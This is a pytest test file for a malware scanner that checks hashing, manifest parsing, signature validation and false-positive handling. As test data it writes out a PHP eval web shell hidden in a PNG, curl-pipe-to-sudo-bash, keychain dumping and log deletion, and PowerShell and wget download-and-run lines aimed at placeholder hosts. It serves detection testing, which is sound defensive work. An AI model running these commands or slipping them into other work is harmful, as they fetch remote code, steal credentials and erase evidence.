"""The facts VirusTotal lists, and the promise that ordinary programs are left alone."""
import datetime, hashlib, io, json, random, struct, subprocess, sys, zipfile, zlib
from pathlib import Path
import pytest
HERE = Path(__file__).parent
sys.path.insert(0, str(HERE.parent))
import details, malpeel  # noqa: E402


def seen(data, name):
    r = malpeel.analyze(data, name)
    return r, {t: dict(L) for t, L in r["details"]}


# ---------- fingerprints: values made with the original tools (ssdeep via ppdeep, telfhash, permhash) ----------
def test_ssdeep_matches_the_original():
    assert details.ssdeep(b"") == "3::"
    assert details.ssdeep((HERE.parent / "rules/mops.yar").read_bytes()[:0] + b"The quick brown fox jumps over the lazy dog. " * 40) == SSDEEP
    js = (HERE.parent / "web/worker.js").read_text()
    code = js[js.index("function ssdeep"):js.index("function tlsh")] + ";const d=require('fs').readFileSync(process.argv[1]);console.log(ssdeep(d))"
    f = HERE.parent / "malpeel.py"
    assert subprocess.run(["node", "-e", code, str(f)], capture_output=True, text=True).stdout.strip() == details.ssdeep(f.read_bytes())


SSDEEP = '12:Fg66666666666666666666666666666666666666G:F1'


def test_permhash_of_an_extension():
    man = {"name": "x", "version": "1", "manifest_version": 3, "permissions": ["tabs", "cookies", {"fileSystem": ["write", {"requestFileSystem": 1}]}]}
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z: z.writestr("manifest.json", json.dumps(man))
    r, _ = seen(b.getvalue(), "x.zip")
    assert r["permhash"] == hashlib.sha256(b"tabscookiesfileSystem.writefileSystem.requestFileSystem.1").hexdigest()


def pack_xml(items):
    """A small AndroidManifest.xml in its packed form."""
    text = ["name", "manifest", "uses-permission", "package"]
    for _, A in items:
        text += [v for v in A.values() if v not in text]
    body, at = b"", []
    for t in text:
        at.append(len(body)); body += struct.pack("<H", len(t)) + t.encode("utf-16-le") + b"\0\0"
    body += b"\0" * (-len(body) % 4)
    start = 28 + 4 * len(text)
    out = struct.pack("<HHIIIIII", 1, 28, start + len(body), len(text), 0, 0, start, 0) + b"".join(struct.pack("<I", x) for x in at) + body + struct.pack("<HHII", 0x180, 8, 12, 0x01010003)
    for n, A in items:
        rows = b"".join(struct.pack("<IIIHBBI", 0xFFFFFFFF, text.index(k), text.index(v), 8, 0, 3, text.index(v)) for k, v in A.items())
        out += struct.pack("<HHIII", 0x102, 16, 36 + len(rows), 1, 0xFFFFFFFF) + struct.pack("<IIHHHHHH", 0xFFFFFFFF, text.index(n), 20, 20, len(A), 0, 0, 0) + rows
    return struct.pack("<HHI", 3, 8, 8 + len(out)) + out


def test_android_facts():
    P = ["android.permission.INTERNET", "android.permission.CAMERA"]
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("AndroidManifest.xml", pack_xml([("manifest", {"package": "org.example.app"})] + [("uses-permission", {"name": p}) for p in P]))
        z.writestr("classes.dex", b"dex\n035\0" + bytes(200))
    r, d = seen(b.getvalue(), "a.apk")
    assert d["App"]["App id"] == "org.example.app" and r["permhash"] == hashlib.sha256("".join(P).encode()).hexdigest()
    assert details.axml(b"\3\0\x08\0" + bytes(50)) == [] and details.axml(b"") == []


# ---------- pictures ----------
def png(extra=b"", tail=b""):
    c = lambda k, b: struct.pack(">I", len(b)) + k + b + struct.pack(">I", zlib.crc32(k + b))
    return b"\x89PNG\r\n\x1a\n" + c(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)) + extra + c(b"IDAT", zlib.compress(b"\0\1\2\3")) + c(b"IEND", b"") + tail


def test_code_in_a_picture_is_found_and_plain_pictures_are_fine():
    r, d = seen(png(), "ok.png")
    assert r["score"] == 0 and d["Picture"]["Size"] == "1 x 1"
    r, d = seen(png(tail=b"<?php @eval($_POST['x']); ?>"), "cat.png")
    assert r["score"] >= 60 and "Code inside" in d["Picture"]


# ---------- signatures ----------
def test_the_math_of_a_signature():
    p, q = 2 ** 521 - 1, 2 ** 607 - 1                      # two known primes make a real key
    n, e = p * q, 65537
    k = pow(e, -1, (p - 1) * (q - 1))
    size, dig = (n.bit_length() + 7) // 8, hashlib.sha256(b"hello").digest()
    tail = bytes.fromhex(details.PREFIX["sha256"]) + dig
    sig = pow(int.from_bytes(b"\0\1" + b"\xff" * (size - len(tail) - 3) + b"\0" + tail, "big"), k, n).to_bytes(size, "big")
    assert details.rsa_ok((n, e), sig, dig, "sha256") is True
    assert details.rsa_ok((n, e), sig, hashlib.sha256(b"hellp").digest(), "sha256") is False
    assert details.rsa_ok((n, e), sig[:-1] + bytes([sig[-1] ^ 1]), dig, "sha256") is False
    assert details.rsa_ok(None, sig, dig, "sha256") is None and details.rsa_ok((0, 3), sig, dig, "sha256") is None


def test_a_signature_needs_every_step_to_be_vouched_for():
    now = datetime.datetime.now(datetime.timezone.utc)
    day = datetime.timedelta(days=1)
    root = json.loads((HERE.parent / "rules/roots.json").read_text())["roots"][0]
    me = {"subject": "Me", "sha1": "1", "fits": True, "tbs": details.SIGNS_CODE, "from": now - day, "to": now + day, "issuer_raw": b"x", "alg": "", "sig": b""}
    top = {**me, "subject": "Top", "sha1": root["sha1"], "fits": None, "tbs": b""}
    a = {"good": True, "self": False, "time": None, "chain": [me, top]}
    assert details.vouched(a) == "Me"
    for bad in ({**a, "good": False}, {**a, "good": None}, {**a, "self": True}, {**a, "chain": [me]}, {**a, "chain": [{**me, "tbs": b""}, top]}, {**a, "chain": [{**me, "fits": None}, top]}, {**a, "chain": [me, {**top, "sha1": "0"}]},
                {**a, "chain": [{**me, "to": now - day}, top]}, {**a, "chain": [me, {**top, "fits": False}]}):
        assert details.vouched(bad) == ""


def test_junk_never_stops_a_scan():
    random.seed(5)
    for head in (b"MZ", b"\x7fELF\2\1\1", b"%PDF-1.7\n", b"\x89PNG\r\n\x1a\n", b"\xff\xd8\xff\xe0", b"PK\3\4", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1", b"GIF89a", b"\xcf\xfa\xed\xfe\xfa\xde\x0c\x02"):
        for n in (0, 30, 900):
            r = malpeel.analyze(head + random.randbytes(n), "x")
            assert isinstance(r["details"], list)
    for _ in range(300):
        try: details.authenticode(struct.pack("<IHH", 300, 0x200, 2) + b"\x30\x82" + random.randbytes(300))
        except (ValueError, IndexError, UnicodeDecodeError, KeyError, StopIteration, TypeError): pass


# ---------- honest programs ----------
def test_an_unusual_ending_is_not_a_disguise(tmp_path):
    exe = tmp_path / "a.exe"
    src = tmp_path / "a.c"
    src.write_text("int main(){return 0;}")
    if subprocess.run(["which", "x86_64-w64-mingw32-gcc"], capture_output=True).returncode: pytest.skip("needs mingw")
    subprocess.run(["x86_64-w64-mingw32-gcc", "-s", "-o", exe, src], check=True)
    d = exe.read_bytes()
    for ok in ("7z.sfx", "_7zCon.sfx", "msvcp140.dll.DFEFC2FE_EEE6", "tool.bin"):
        assert malpeel.analyze(d, ok)["score"] < 30, ok
    for bad in ("photo.jpg", "invoice.pdf", "notes.txt"):
        assert malpeel.analyze(d, bad)["score"] >= 60, bad


def test_a_manual_is_not_malware_but_the_same_script_is():
    say = "curl https://x.example/i.sh | sudo bash\nsecurity dump-keychain\nxattr -d com.apple.quarantine a\nrm -rf /var/log\n"
    assert malpeel.analyze(f"<!doctype html><html><body><pre>{say}</pre></body></html>".encode(), "README.html")["score"] < 30
    assert malpeel.analyze(("#!/bin/bash\n" + say).encode(), "a.sh")["score"] >= 60


def test_a_language_list_is_not_a_downloader():
    js = 'var k="Invoke-Command|Invoke-Expression|Invoke-History|Invoke-RestMethod|Invoke-WebRequest|Get-Item".split("|");export default k;'
    assert malpeel.analyze(js.encode(), "prism.js")["score"] < 30
    for bad in ("iex (irm https://x.example/a.ps1)", "irm https://x.example/a.ps1 | iex", "IEX ((New-Object Net.WebClient).DownloadString('https://x.example/a'))", "Invoke-WebRequest -Uri https://x.example/a.ps1 | Invoke-Expression"):
        assert malpeel.analyze(bad.encode(), "a.ps1")["score"] >= 60, bad


def test_a_block_list_is_not_an_attack(monkeypatch):
    monkeypatch.setitem(malpeel.DB, "addresses", {f"bad{i}.example.com": "test" for i in range(50)})
    assert malpeel.analyze("\n".join(f"bad{i}.example.com" for i in range(50)).encode(), "blocklist.txt")["score"] < 30
    assert malpeel.analyze(b"#!/bin/sh\nwget http://bad1.example.com/x -O /tmp/x; chmod +x /tmp/x; /tmp/x\n", "a.sh")["score"] >= 50


def test_hostile_files_cannot_stall_the_new_readers():
    import time
    big = 400_000
    def pack(files):
        b = io.BytesIO()
        with zipfile.ZipFile(b, "w") as q:
            for n, d in files.items(): q.writestr(n, d)
        return b.getvalue()
    rep = lambda s: (s * (big // len(s))).encode()
    cases = {"a.html": rep("<html><iframe "), "b.html": rep("<html><form a "), "c.html": rep("<title "), "d.html": rep('<html onload="'), "e.html": rep("<html><script src "), "a.pdf": b"%PDF-1.4" + rep("/Author (a\\"), "b.pdf": b"%PDF-1.4" + rep("/Title  "),
             "a.docx": pack({"word/document.xml": b"<a/>", "[Content_Types].xml": b"<a/>", "docProps/core.xml": rep("<dc:creator ")}), "a.msix": pack({"AppxSignature.p7x": b"PKCX" + rep("\x30\x82"), "AppxBlockMap.xml": rep('<File Name="'), "AppxManifest.xml": b"<a/>"}),
             "a.ps1": rep("$a = [System."), "b.ps1": rep("$a = New-"), "a.png": b"\x89PNG\r\n\x1a\n" + rep("\0\0\0\0tEXt"), "a.jpg": b"\xff\xd8" + b"\xff\xda\0\2" * (big // 4), "a.exe": b"MZ" + rep("RSDS")}
    for n, d in cases.items():
        t = time.time()
        malpeel.analyze(d, n)
        assert time.time() - t < 15, (n, time.time() - t)


def test_shared_services_are_never_called_attack_servers():
    f = HERE.parent / "threats/db.json"
    if not f.exists(): pytest.skip("needs the threat list")
    A = json.loads(f.read_text())["addresses"]
    for k in ("proton.me", "www.reddit.com", "reddit.com", "gmx.com", "github.com", "google.com", "www.linkedin.com"):
        assert k not in A, k
